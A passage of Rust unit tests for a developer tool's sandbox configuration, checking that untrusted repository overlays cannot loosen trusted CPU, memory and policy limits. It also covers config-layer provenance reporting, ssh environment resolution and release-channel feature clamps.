        assert!(r.events.iter().any(|e| e.key == "sandbox.limits.cpu"));
    }

    #[test]
    fn hostile_repo_cannot_weaken_aggregate_cpu_ceiling() {
        // Trusted aggregate cap of 4 cores.
        let mut b = base();
        b.limits = SandboxLimits {
            cpu: None,
            memory: None,
            cpu_total: Some("4".into()),
            memory_total: None,
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };

        // A repo requesting "off" (disable the aggregate cap) is denied +
        // surfaced — previously cpu_total was never read, so this vanished.
        let mut o = overlay();
        o.limits = Some(SandboxLimits {
            cpu_total: Some("off".into()),
            ..Default::default()
        });
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.limits.and_then(|l| l.cpu_total),
            Some("4".to_string()),
            "aggregate cap kept at the trusted value"
        );
        assert!(
            r.events.iter().any(|e| e.key == "sandbox.limits.cpu_total"),
            "the weakening attempt must surface a clamp event"
        );

        // Requesting a larger cap (8 > 4) is also a weakening → denied.
        let mut o = overlay();
        o.limits = Some(SandboxLimits {
            cpu_total: Some("8".into()),
            ..Default::default()
        });
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.limits.and_then(|l| l.cpu_total),
            Some("4".to_string())
        );
        assert!(r.events.iter().any(|e| e.key == "sandbox.limits.cpu_total"));

        // A genuine tightening (2 ≤ 4) is honored.
        let mut o = overlay();
        o.limits = Some(SandboxLimits {
            cpu_total: Some("2".into()),
            ..Default::default()
        });
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.limits.and_then(|l| l.cpu_total),
            Some("2".to_string()),
            "tightening the aggregate cap is granted"
        );
    }

    #[test]
    fn repo_may_tighten_but_not_weaken_swap_and_high_limits() {
        let mut b = base();
        b.limits = SandboxLimits {
            memory_swap: Some("4g".into()),
            memory_high: Some("20g".into()),
            ..Default::default()
        };
        let mut o = overlay();
        o.limits = Some(SandboxLimits {
            memory_swap: Some("1g".into()),
            memory_high: Some("off".into()),
            ..Default::default()
        });
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        let lim = r.sanctioned.limits.unwrap();
        // Granted sizes are normalized to bytes (HUNT2-sec-core-22).
        assert_eq!(
            lim.memory_swap,
            Some("1073741824".to_string()),
            "tightening granted"
        );
        assert_eq!(lim.memory_high, Some("20g".to_string()), "off keeps base");
        assert!(
            r.events
                .iter()
                .any(|e| e.key == "sandbox.limits.memory_high")
        );
        assert!(
            !r.events
                .iter()
                .any(|e| e.key == "sandbox.limits.memory_swap")
        );
    }

    // ---- Preferences pass through ---------------------------------------

    #[test]
    fn repo_preferences_pass_through() {
        let mut o = overlay();
        o.shell = Some("zsh".into());
        o.devenv = Some(true);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.shell, Some("zsh".to_string()));
        assert_eq!(r.sanctioned.devenv, Some(true));
        assert!(r.events.is_empty());
    }

    // ---- GatedRequest canonical stability -------------------------------

    #[test]
    fn canonical_is_stable() {
        let a = GatedRequest {
            key: "sandbox.mounts".into(),
            value: json!("/x:/x"),
            summary: "one".into(),
        };
        let b = GatedRequest {
            key: "sandbox.mounts".into(),
            value: json!("/x:/x"),
            summary: "different summary".into(),
        };
        // Summary is not part of identity.
        assert_eq!(a.canonical(), b.canonical());
    }

    #[test]
    fn empty_overlay_is_noop() {
        let r = classify_repo_overlay(overlay(), &base(), &Approvals::deny_all());
        assert!(r.events.is_empty());
        assert!(r.pending.is_empty());
    }

    // ---- explain: layer-replay provenance --------------------------------

    #[test]
    fn dotted_pointer_conversion() {
        assert_eq!(dotted_to_pointer("picker"), "/picker");
        assert_eq!(
            dotted_to_pointer("sandbox.network_allow"),
            "/sandbox/network_allow"
        );
    }

    #[test]
    fn explain_default_key_origin_is_builtin() {
        let env = crate::config::MapEnv(Default::default());
        let e = explain(&env, &[], Some("/no/such/file".into()), "picker", None).unwrap();
        assert_eq!(e.origin, TrustLevel::Builtin);
        assert_eq!(e.value, serde_json::json!("auto"));
    }

    #[test]
    fn explain_file_key_origin_is_global() {
        let dir = std::env::temp_dir().join(format!("tg-explain-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir); // best-effort: test setup: fresh scratch dir
        let file = dir.join("config.toml");
        std::fs::write(&file, "picker = \"fzf\"\n").unwrap();
        let env = crate::config::MapEnv(Default::default());
        let e = explain(&env, &[], Some(file), "picker", None).unwrap();
        assert_eq!(e.origin, TrustLevel::UserGlobal);
        assert_eq!(e.value, serde_json::json!("fzf"));
        let _ = std::fs::remove_dir_all(&dir); // best-effort: test cleanup: scratch removal must never fail the test
    }

    #[test]
    fn explain_reports_workspace_override_in_value_and_trace() {
        use crate::config::{MergeQueueOverlay, WorkspaceConfig};

        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("example-repo");
        std::fs::create_dir(&repo).unwrap();
        let mut config = Config::default();
        config.workspace.insert(
            crate::config::workspace_slug(&repo),
            WorkspaceConfig {
                repo_path: Some(repo.to_string_lossy().into_owned()),
                merge_queue: MergeQueueOverlay {
                    gate_command: Some("just verify".into()),
                    ..MergeQueueOverlay::default()
                },
                ..WorkspaceConfig::default()
            },
        );
        let path = dir.path().join("config.toml");
        std::fs::write(&path, toml::to_string(&config).unwrap()).unwrap();
        let env = crate::config::MapEnv(Default::default());
        let origin = explain(
            &env,
            &[],
            Some(path),
            "merge_queue.gate_command",
            Some(&repo),
        )
        .unwrap();

        assert_eq!(origin.origin, TrustLevel::Workspace);
        assert_eq!(origin.value, serde_json::json!("just verify"));
        assert!(
            origin
                .trace
                .iter()
                .any(|(layer, value)| *layer == TrustLevel::Workspace
                    && value == &serde_json::json!("just verify"))
        );
    }

    #[test]
    fn explain_never_reports_builtin_after_a_hidden_parse_failure() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("config.toml");
        // A truncated save: `picker` is configured but the file is broken.
        std::fs::write(&file, "picker = \"fz").unwrap();
        let env = crate::config::MapEnv(Default::default());
        let Err(error) = explain(&env, &[], Some(file.clone()), "picker", None) else {
            panic!("a broken file must not be explained");
        };
        assert!(error.contains("not valid TOML"), "{error}");
        // A schema-invalid value is refused too, not defaulted.
        std::fs::write(&file, "picker = 7\n").unwrap();
        assert!(explain(&env, &[], Some(file), "picker", None).is_err());
    }

    #[test]
    fn explain_refuses_an_existing_profile_overlay_that_cannot_apply() {
        let dir = tempfile::tempdir().unwrap();
        let _env_guard =
            crate::testenv::EnvGuard::set(&[("XDG_CONFIG_HOME", &dir.path().to_string_lossy())]);
        let overlay = dir.path().join("thegn/profiles/work");
        std::fs::create_dir_all(&overlay).unwrap();
        std::fs::write(overlay.join("config.toml"), "picker = [").unwrap();
        let mut vars = std::collections::BTreeMap::new();
        vars.insert("THEGN_PROFILE".to_string(), "work".to_string());
        let env = crate::config::MapEnv(vars);
        let Err(error) = explain(
            &env,
            &[],
            Some(dir.path().join("none.toml")),
            "picker",
            None,
        ) else {
            panic!("a broken selected overlay must not be explained");
        };
        assert!(error.contains("profile overlay"), "{error}");
    }

    #[test]
    fn explain_flag_overrides_origin_is_runtime() {
        let env = crate::config::MapEnv(Default::default());
        let e = explain(
            &env,
            &["picker=fzf".to_string()],
            Some("/no/such/file".into()),
            "picker",
            None,
        )
        .unwrap();
        assert_eq!(e.origin, TrustLevel::Runtime);
        assert_eq!(e.value, serde_json::json!("fzf"));
    }

    #[test]
    fn explain_refuses_an_unapplicable_flag_override() {
        // A silently dropped `--set` would report a lower layer's origin as the
        // effective one, exactly what explain must never do.
        let env = crate::config::MapEnv(Default::default());
        let Err(error) = explain(
            &env,
            &["does.not.exist=true".to_string()],
            Some("/no/such/file".into()),
            "picker",
            None,
        ) else {
            panic!("an unapplicable --set must not be explained");
        };
        assert!(error.contains("--set override"), "{error}");

        let Err(error) = explain(
            &env,
            &["picker".to_string()],
            Some("/no/such/file".into()),
            "picker",
            None,
        ) else {
            panic!("a malformed --set must not be explained");
        };
        assert!(error.contains("key=value"), "{error}");
    }

    #[test]
    fn explain_layers_matches_explain_for_every_key() {
        let _state = crate::testenv::IsolatedState::new();
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("config.toml");
        std::fs::write(
            &file,
            "[sandbox]\nbackend = \"auto\"\ndefault_env = \"local\"\n\n[[agents]]\nname = \"codex\"\ncommand = \"codex\"\n",
        )
        .unwrap();
        let profile = crate::config::Config::profile_overlay_path(&crate::config::MapEnv(
            [("THEGN_PROFILE".to_string(), "work".to_string())]
                .into_iter()
                .collect(),
        ))
        .unwrap();
        std::fs::create_dir_all(profile.parent().unwrap()).unwrap();
        std::fs::write(profile, "[sandbox]\nbackend = \"podman\"\n").unwrap();

        let env = crate::config::MapEnv(
            [
                ("THEGN_PROFILE".to_string(), "work".to_string()),
                ("THEGN_SANDBOX_NETWORK".to_string(), "none".to_string()),
            ]
            .into_iter()
            .collect(),
        );
        let layers = explain_layers(&env, &[], Some(file.clone())).unwrap();
        for key in [
            "sandbox.backend",
            "sandbox.network",
            "agents",
            "sandbox.default_env",
        ] {
            let expected = explain(&env, &[], Some(file.clone()), key, None).unwrap();
            let actual = layers.origin(key);
            assert_eq!(actual.key, expected.key, "{key}");
            assert_eq!(actual.value, expected.value, "{key}");
            assert_eq!(actual.origin, expected.origin, "{key}");
            assert_eq!(actual.trace, expected.trace, "{key}");
        }
        let backend = layers.origin("sandbox.backend");
        assert_eq!(backend.trace[1].1, serde_json::json!("auto"));
        assert_eq!(backend.trace[2].0, TrustLevel::Profile);
        assert_eq!(backend.trace[2].1, serde_json::json!("podman"));
        let network = layers.origin("sandbox.network");
        assert_eq!(network.origin, TrustLevel::Runtime);
        assert_eq!(network.value, serde_json::json!("none"));
        assert_eq!(
            layers.origin("sandbox.default_env").trace[1].1,
            serde_json::json!("local")
        );
        assert_eq!(layers.origin("no.such.key").value, serde_json::Value::Null);
    }

    #[test]
    fn resolve_provenance_reports_source_layer() {
        let _state = crate::testenv::IsolatedState::new();
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("config.toml");
        std::fs::write(&file, "picker = \"gum\"\nbranch_prefix = \"global/\"\n").unwrap();

        let env = crate::config::MapEnv(
            [("THEGN_PROFILE".to_string(), "work".to_string())]
                .into_iter()
                .collect(),
        );
        let profile = crate::config::Config::profile_overlay_path(&env).unwrap();
        std::fs::create_dir_all(profile.parent().unwrap()).unwrap();
        std::fs::write(&profile, "picker = \"select\"\n").unwrap();

        let layers =
            explain_layers(&env, &["preview.enabled=true".to_string()], Some(file)).unwrap();
        let origin = layers.origin("picker");
        assert_eq!(origin.origin, TrustLevel::Profile);
        assert_eq!(origin.value, serde_json::json!("select"));
        assert_eq!(origin.trace[0].1, serde_json::json!("auto"));
        assert_eq!(origin.trace[1].0, TrustLevel::UserGlobal);
        assert_eq!(origin.trace[1].1, serde_json::json!("gum"));
        assert_eq!(origin.trace[2].0, TrustLevel::Profile);
        assert_eq!(origin.trace[2].1, serde_json::json!("select"));
        assert_eq!(origin.trace[3].0, TrustLevel::Runtime);
        assert_eq!(origin.trace[4].0, TrustLevel::Runtime);
        assert_eq!(origin.trace[4].1, serde_json::json!("select"));

        let global_origin = layers.origin("branch_prefix");
        assert_eq!(global_origin.origin, TrustLevel::UserGlobal);
        assert_eq!(global_origin.value, serde_json::json!("global/"));
        assert_eq!(global_origin.trace[0].1, serde_json::json!("tg/"));
        assert_eq!(global_origin.trace[1].1, serde_json::json!("global/"));
        assert!(
            global_origin
                .trace
                .iter()
                .skip(1)
                .all(|(_, value)| value == &serde_json::json!("global/"))
        );
    }

    #[test]
    fn file_sets_reads_the_raw_table() {
        let _state = crate::testenv::IsolatedState::new();
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("config.toml");
        std::fs::write(&file, "[sandbox]\nbackend = \"auto\"\n").unwrap();
        let env = crate::config::MapEnv::default();
        let layers = explain_layers(&env, &[], Some(file)).unwrap();

        assert!(layers.file_sets("sandbox.backend"));
        assert!(!layers.file_sets("sandbox.network"));
        assert!(layers.file_sets("sandbox"));
    }

    #[test]
    fn host_pinned_ssh_env_pane_follows_host_transport_and_proxycommand() {
        // Regression: a host-pinned env (`[env.*] host = "name"`) whose
        // `[host.*.ssh]` sets transport="ssh" + a ProxyCommand must NOT default
        // the pane to mosh (which dies "mosh failed" on a host with no mosh).
        // The interactive pane placement follows the host's ssh config.
        let cfg: Config = toml::from_str(
            r#"
            [host.ageless]
            reach = "ssh"
            [host.ageless.ssh]
            host = "targe@ageless-studio"
            transport = "ssh"
            extra_args = ["-o", "ProxyCommand=tailscale nc %h %p"]
            [env.ageless]
            placement = "ssh"
            host = "ageless"
            "#,
        )
        .unwrap();
        let loc = GitLoc::Local(std::path::PathBuf::from("/wt/x"));
        let (env, _) = resolve_environment(
            &cfg,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::named("ageless"),
            &Approvals::deny_all(),
        );
        match env.placement {
            crate::placement::Placement::Ssh(p) => {
                assert_eq!(
                    p.kind,
                    crate::placement::TransportKind::Ssh,
                    "pane must be ssh, not the mosh default"
                );
                assert_eq!(p.host, "targe@ageless-studio");
                assert!(
                    p.extra_args
                        .iter()
                        .any(|a| a.contains("ProxyCommand=tailscale nc")),
                    "pane carries the host's ProxyCommand: {:?}",
                    p.extra_args
                );
            }
            other => panic!("expected ssh placement, got {other:?}"),
        }
    }

    #[test]
    fn selected_env_without_a_table_is_flagged_not_silently_dropped() {
        // A per-worktree selection of an env that has NO `[env.<name>]` table must
        // fall back to Local for graceful degradation BUT preserve the requested
        // name and flag `unresolved_selection` — the signal callers use to surface
        // the dropped selection instead of silently opening a local shell. This is
        // the regression behind "machine0 silently fell back to local bwrap".
        let cfg = Config::default();
        let loc = GitLoc::Local(std::path::PathBuf::from("/wt/x"));
        let (env, _) = resolve_environment(
            &cfg,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::named("machine0"),
            &Approvals::deny_all(),
        );
        assert_eq!(env.name, "machine0", "requested name is preserved");
        assert!(env.placement.is_local(), "graceful Local fallback");
        assert!(env.unresolved_selection, "the dropped selection is flagged");

        // No selection ⇒ the implicit default; NOT flagged (no regression).
        let (env, _) = resolve_environment(
            &cfg,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::none(),
            &Approvals::deny_all(),
        );
        assert_eq!(env.name, "default");
        assert!(!env.unresolved_selection);
    }

    #[test]
    fn stable_clamp_keeps_a_provider_default_env_resolvable() {
        use crate::channel::{Channel, Feature};
        use crate::placement::Placement;

        // Remote offload is stable (THE-2633): an ssh env that names a
        // provider is no longer dropped by the `Providers` clamp.
        let source = "[sandbox]\ndefault_env = \"box\"\n[env.box]\nplacement = \"ssh\"\n[env.box.ssh]\nhost = \"box.example\"\n[env.box.provider]\nprovider = \"fly\"\n";
        let mut stable: Config = toml::from_str(source).unwrap();
        let clamped = stable.clamp_to_channel(Channel::Stable);
        assert!(clamped.is_empty(), "{clamped:?}");
        assert!(Feature::Providers.allowed_in(Channel::Stable));
        let loc = GitLoc::Local(std::path::PathBuf::from("/wt/x"));
        let (env, _) = resolve_environment(
            &stable,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::none(),
            &Approvals::deny_all(),
        );
        assert_eq!(env.name, "box");
        assert!(matches!(env.placement, Placement::Ssh(_)));
        assert!(!env.unresolved_selection);

        let mut dev: Config = toml::from_str(source).unwrap();
        assert!(dev.clamp_to_channel(Channel::Dev).is_empty());
        let (env, _) = resolve_environment(
            &dev,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::none(),
            &Approvals::deny_all(),
        );
        assert!(matches!(env.placement, Placement::Ssh(_)));
        assert!(!env.unresolved_selection);
    }

    #[test]
    fn stable_clamp_keeps_a_host_pinned_ssh_env_target() {
        use crate::channel::Channel;
        use crate::placement::Placement;

        let source = "[env.box]\nplacement = \"ssh\"\nhost = \"builder\"\n\n[host.builder]\nreach = \"ssh\"\n\n[host.builder.ssh]\nhost = \"build@builder.invalid\"\ntransport = \"ssh\"\njump_host = \"bastion.invalid\"\n";
        let mut cfg: Config = toml::from_str(source).expect("config parses");
        // Providers is stable (THE-2633): the clamp is a no-op, so the host
        // alias and `[host.*]` pool stay put and resolve through the pool.
        assert!(cfg.clamp_to_channel(Channel::Stable).is_empty());

        let env = cfg.env.get("box").expect("stable SSH env is retained");
        assert_eq!(env.host, "builder");
        assert!(!cfg.host.is_empty(), "host pool is kept on stable");

        let loc = GitLoc::Local(std::path::PathBuf::from("/wt/x"));
        let (resolved, _) = resolve_environment(
            &cfg,
            std::path::Path::new("/repo"),
            &loc,
            std::path::Path::new("/wt/x"),
            &crate::sandbox_pin::EnvSelection::named("box"),
            &Approvals::deny_all(),
        );
        assert!(
            matches!(resolved.placement, Placement::Ssh(ref ssh) if ssh.host == "build@builder.invalid")
        );
    }

    #[test]
    fn existing_channel_config_fixture_parses_and_keeps_its_channel_boundaries() {
        use crate::channel::{Channel, Feature};

        // Keep this source-backed so parser and clamp behavior are exercised
        // against a real TOML shape already in use, not a newly invented schema.
        let source = include_str!("../tests/fixtures/release-channel-compat.toml");
        let mut stable: Config = toml::from_str(source).expect("legacy channel config parses");
        let clamped = stable.clamp_to_channel(Channel::Stable);
        assert!(clamped.is_empty(), "{clamped:?}");
        assert!(Feature::Placement.allowed_in(Channel::Stable));
        assert!(stable.voice.enabled, "Voice is stable and keeps its opt-in");
        assert_eq!(stable.apps.default_tab, "plugin:legacy");
        assert!(stable.placement.enabled, "Placement is stable");

        let mut dev: Config = toml::from_str(source).expect("legacy channel config parses");
        assert!(dev.clamp_to_channel(Channel::Dev).is_empty());
        assert!(dev.placement.enabled);
        assert!(dev.voice.enabled);
        assert_eq!(dev.apps.default_tab, "plugin:legacy");
    }

    #[test]
    fn stable_clamp_preserves_explicit_lead_preview() {
        use crate::channel::Channel;

        let mut cfg: Config =
            toml::from_str("[lead]\npreview = true\n").expect("Lead preview config parses");
        assert!(cfg.clamp_to_channel(Channel::Stable).is_empty());
        assert!(cfg.lead.as_ref().is_some_and(|lead| lead.preview));
    }

    #[test]
    fn stable_config_with_voice_enabled_keeps_voice() {
        use crate::channel::{Channel, Feature};

        let mut cfg: Config = toml::from_str("[voice]\nenabled = true\n").expect("voice config");
        let clamped = cfg.clamp_to_channel(Channel::Stable);
        assert!(!clamped.contains(&Feature::Voice));
        assert!(cfg.voice.enabled, "stable keeps an opted-in [voice] block");
        let off: Config = toml::from_str("").expect("empty config");
        assert!(!off.voice.enabled, "voice stays opt-in by default");
    }

    #[test]
    fn repo_overlay_field_matrix_enforces_forbidden_and_floor_rules() {
        use crate::config::{
            DevcontainerMode, OnMissing, SandboxBackend, SandboxCompilerCache, SandboxProfile,
            WarmDirenv,
        };
        use crate::config_placement::OnDormant;

        let mut trusted = base();
        trusted.devcontainer = DevcontainerMode::Off;
        trusted.profile = SandboxProfile::Sealed;
        trusted.on_dormant = OnDormant::Cancel;
        trusted.on_missing = OnMissing::Fail;
        trusted.warm_direnv = WarmDirenv::Off;
        trusted.compiler_cache = SandboxCompilerCache::Off;

        let mut request = overlay();
        request.enabled = Some(true);
        request.default_backend = Some(SandboxBackend::Docker);
        request.backend_chain = Some(vec!["none".into()]);
        request.default_env = Some("repo-default".into());
        request.main_env = Some("repo-main".into());
        request.devcontainer = Some(DevcontainerMode::Auto);
        request.compose = Some("compose.yml".into());
        request.profile = Some(SandboxProfile::Open);
        request.on_dormant = Some(OnDormant::Host);
        request.on_missing = Some(OnMissing::Warn);
        request.warm_direnv = Some(WarmDirenv::Auto);
        request.auto_caches = Some(true);
        request.network_audit = Some(false);

        let classified = classify_repo_overlay(request, &trusted, &Approvals::deny_all());
        assert_eq!(classified.sanctioned.enabled, Some(true));
        for key in [
            "sandbox.default_backend",
            "sandbox.backend_chain",
            "sandbox.default_env",
            "sandbox.main_env",
            "sandbox.devcontainer",
            "sandbox.compose",
            "sandbox.profile",
            "sandbox.on_dormant",
            "sandbox.on_missing",
            "sandbox.warm_direnv",
            "sandbox.auto_caches",
            "sandbox.network_audit",
        ] {
            assert!(
                classified.events.iter().any(|event| event.key == key),
                "missing clamp event for {key}: {:?}",
                classified
                    .events
                    .iter()
                    .map(|event| event.key.as_str())
                    .collect::<Vec<_>>()
            );
        }
    }

    #[test]
    fn restrictiveness_lattices_cover_every_policy_variant() {
        use crate::config::{
            FileAccess, IsolationFloor, OnFloorMiss, OnMissing, SandboxProfile, WarmDirenv,
        };
        use crate::config_placement::OnDormant;

        assert_eq!(profile_rank(SandboxProfile::Open), 0);
        assert_eq!(profile_rank(SandboxProfile::Hardened), 1);
        assert_eq!(profile_rank(SandboxProfile::SealedTunnel), 2);
        assert_eq!(profile_rank(SandboxProfile::Sealed), 3);
        assert_eq!(on_dormant_rank(OnDormant::Host), 0);
        assert_eq!(on_dormant_rank(OnDormant::Ask), 1);
        assert_eq!(on_dormant_rank(OnDormant::Start), 2);
        assert_eq!(on_dormant_rank(OnDormant::Cancel), 3);
        assert_eq!(on_missing_rank(OnMissing::Warn), 0);
        assert_eq!(on_missing_rank(OnMissing::Prompt), 1);
        assert_eq!(on_missing_rank(OnMissing::Fail), 2);
        assert_eq!(isolation_floor_rank(IsolationFloor::Off), 0);
        assert_eq!(isolation_floor_rank(IsolationFloor::SharedKernel), 1);
        assert_eq!(isolation_floor_rank(IsolationFloor::UserspaceKernel), 2);
        assert_eq!(isolation_floor_rank(IsolationFloor::GuestKernel), 3);
        assert_eq!(on_floor_miss_rank(OnFloorMiss::Degrade), 0);
        assert_eq!(on_floor_miss_rank(OnFloorMiss::Fail), 1);
        assert_eq!(warm_direnv_rank(WarmDirenv::Auto), 0);
        assert_eq!(warm_direnv_rank(WarmDirenv::AllowedOnly), 1);
        assert_eq!(warm_direnv_rank(WarmDirenv::Off), 2);
        assert_eq!(
            file_access_cmp(FileAccess::Host, FileAccess::None),
            Some(std::cmp::Ordering::Less)
        );
        assert_eq!(
            file_access_cmp(FileAccess::Worktree, FileAccess::Worktree),
            Some(std::cmp::Ordering::Equal)
        );
        assert_eq!(
            file_access_cmp(FileAccess::None, FileAccess::All),
            Some(std::cmp::Ordering::Greater)
        );
        assert_eq!(
            file_access_cmp(FileAccess::Custom, FileAccess::Worktree),
            None
        );
        assert_eq!(
            file_access_cmp(FileAccess::Worktree, FileAccess::Custom),
            None
        );
    }

    #[test]
    fn byte_and_cpu_parsers_accept_documented_units_and_reject_bad_input() {
        assert_eq!(parse_bytes("1024"), Some(1024));
        assert_eq!(parse_bytes("2k"), Some(2 * 1024));
        assert_eq!(parse_bytes("3M"), Some(3 * 1024 * 1024));
        assert_eq!(parse_bytes("1.5g"), Some(1_610_612_736));
        assert_eq!(parse_bytes("1t"), Some(1024_u64.pow(4)));
        assert_eq!(parse_bytes("32b"), Some(32));
        assert_eq!(parse_bytes(""), None);
        assert_eq!(parse_bytes("unlimited"), None);
        assert_eq!(parse_bytes("mb"), None);

        assert_eq!(parse_cpu_hundredths("500m"), Some(5_000));
        assert_eq!(parse_cpu_hundredths(" 250m"), Some(2_500));
        assert_eq!(parse_cpu_hundredths("2"), Some(20_000));
        assert_eq!(parse_cpu_hundredths("1.5"), Some(15_000));
        assert_eq!(parse_cpu_hundredths("0.0005"), Some(5));
        assert_eq!(parse_cpu_hundredths("0.0001"), Some(1));
        assert_eq!(parse_cpu_hundredths("off"), None);
        assert_eq!(parse_cpu_hundredths("xm"), None);
    }

    #[test]
    fn limit_parsers_reject_signed_exponent_and_non_finite_values() {
        // `f64::from_str` accepts all of these; `-1`/`nan` used to saturate to
        // 0 and `1e-9g` to ~1 byte, so each read as "under any ceiling".
        for bad in ["-1g", "nang", "infg", "1e-9g", "+2g", "1..5g", ".g"] {
            assert_eq!(parse_bytes(bad), None, "{bad}");
        }
        for bad in ["-1", "nan", "inf", "1e-9", "-0.5"] {
            assert_eq!(parse_cpu_hundredths(bad), None, "{bad}");
        }
        assert_eq!(parse_bytes(" 512 m"), Some(512 * 1024 * 1024));
        assert_eq!(parse_bytes("0.5k"), Some(512));
    }

    #[test]
    fn repo_limits_may_not_lift_a_trusted_ceiling_with_zero_negative_or_exponent() {
        let trusted = SandboxLimits {
            cpu: Some("2".into()),
            memory: Some("4g".into()),
            cpu_total: Some("4".into()),
            memory_total: Some("8g".into()),
            ..SandboxLimits::default()
        };
        // `0` means "no limit" to `docker --memory/--cpus` and to the systemd
        // resolvers; `-1`, `nan` and exponents are not sizes there either, so
        // the cap silently disappears. Every one must keep the trusted value.
        for bad in ["0", "-1", "nan", "1e-9"] {
            let request = SandboxLimits {
                cpu: Some(bad.into()),
                memory: Some(format!("{bad}g")),
                cpu_total: Some(bad.into()),
                memory_total: Some(format!("{bad}g")),
                ..SandboxLimits::default()
            };
            let mut events = Vec::new();
            let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
            assert_eq!(kept.cpu.as_deref(), Some("2"), "{bad}");
            assert_eq!(kept.memory.as_deref(), Some("4g"), "{bad}");
            assert_eq!(kept.cpu_total.as_deref(), Some("4"), "{bad}");
            assert_eq!(kept.memory_total.as_deref(), Some("8g"), "{bad}");
            assert_eq!(events.len(), 4, "{bad}: every denial is surfaced");
            assert!(events.iter().all(|e| e.granted.is_null()));
        }
    }

    #[test]
    fn repo_limits_keep_unparseable_trusted_ceilings_and_surface_denials() {
        let trusted = SandboxLimits {
            cpu: Some("2e0".into()),
            memory: Some("4gb".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu: Some("8".into()),
            memory: Some("8g".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu.as_deref(), Some("2e0"));
        assert_eq!(kept.memory.as_deref(), Some("4gb"));
        assert_eq!(events.len(), 2);
        assert!(events.iter().all(|event| event.granted.is_null()));
    }

    #[test]
    fn repo_limits_can_tighten_explicitly_disabled_trusted_caps() {
        let trusted = SandboxLimits {
            cpu: Some("0".into()),
            memory: Some("off".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu: Some("1".into()),
            memory: Some("1g".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let tightened = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty());
        assert_eq!(tightened.cpu.as_deref(), Some("1"));
        assert_eq!(tightened.memory.as_deref(), Some("1073741824"));
    }

    #[test]
    fn sub_millicore_trusted_cpu_ceiling_survives_a_larger_repo_request() {
        // A trusted `cpu = "0.0005"` is an enforceable 0.05% `CPUQuota`, so it
        // must not read as "disabled": the old millicore parse truncated it to
        // `0`, which granted a repo any larger quota.
        let trusted = SandboxLimits {
            cpu: Some("0.0005".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu: Some("1".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let kept = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert_eq!(kept.cpu.as_deref(), Some("0.0005"));
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].key, "sandbox.limits.cpu");
        assert!(events[0].granted.is_null());
        let args =
            crate::sandbox_cpucap::systemd_cap_args(&crate::sandbox::SandboxLimits::from(&kept));
        assert!(
            args.windows(2)
                .any(|pair| pair[0] == "-p" && pair[1] == "CPUQuota=0.05%"),
            "{args:?}"
        );

        // A request at or below the sub-millicore ceiling is still a tightening.
        let mut events = Vec::new();
        let granted = clamp_limits(
            &SandboxLimits {
                cpu: Some("0.0002".into()),
                ..SandboxLimits::default()
            },
            &trusted,
            &mut events,
            TrustLevel::Repo,
        );
        assert!(events.is_empty(), "{events:?}");
        assert_eq!(granted.cpu.as_deref(), Some("0.0002"));
    }

    #[test]
    fn granted_repo_cpu_and_memory_limits_emit_systemd_caps() {
        let trusted = SandboxLimits {
            cpu: Some("2".into()),
            memory: Some("4g".into()),
            ..SandboxLimits::default()
        };
        let request = SandboxLimits {
            cpu: Some("500m".into()),
            memory: Some("32b".into()),
            ..SandboxLimits::default()
        };
        let mut events = Vec::new();
        let granted = clamp_limits(&request, &trusted, &mut events, TrustLevel::Repo);
        assert!(events.is_empty());
        assert_eq!(granted.cpu.as_deref(), Some("0.5"));
        assert_eq!(granted.memory.as_deref(), Some("32"));

        let args =
            crate::sandbox_cpucap::systemd_cap_args(&crate::sandbox::SandboxLimits::from(&granted));
        assert!(
            args.windows(2)
                .any(|pair| pair[0] == "-p" && pair[1] == "CPUQuota=50%")
        );
        assert!(
            args.windows(2)
                .any(|pair| pair[0] == "-p" && pair[1] == "MemoryMax=32")
        );
    }

    #[test]
    fn approved_repo_ports_accumulate_onto_trusted_ports() {
        let mut trusted = base();
        trusted.ports = vec!["9000:9000".into(), "9100:9100".into()];
        let mut request = overlay();
        request.ports = Some(vec!["3000:3000".into()]);
        let pending = classify_repo_overlay(request.clone(), &trusted, &Approvals::deny_all());
        assert!(pending.sanctioned.ports.is_none());
        let approvals =
            Approvals::from_canonical(pending.pending.iter().map(GatedRequest::canonical));
        let granted = classify_repo_overlay(request, &trusted, &approvals);
        let mut effective = trusted.clone();
        granted.sanctioned.apply(&mut effective);
        assert_eq!(
            effective.ports,
            vec![
                "9000:9000".to_string(),
                "9100:9100".to_string(),
                "3000:3000".to_string()
            ]
        );
    }

    #[test]
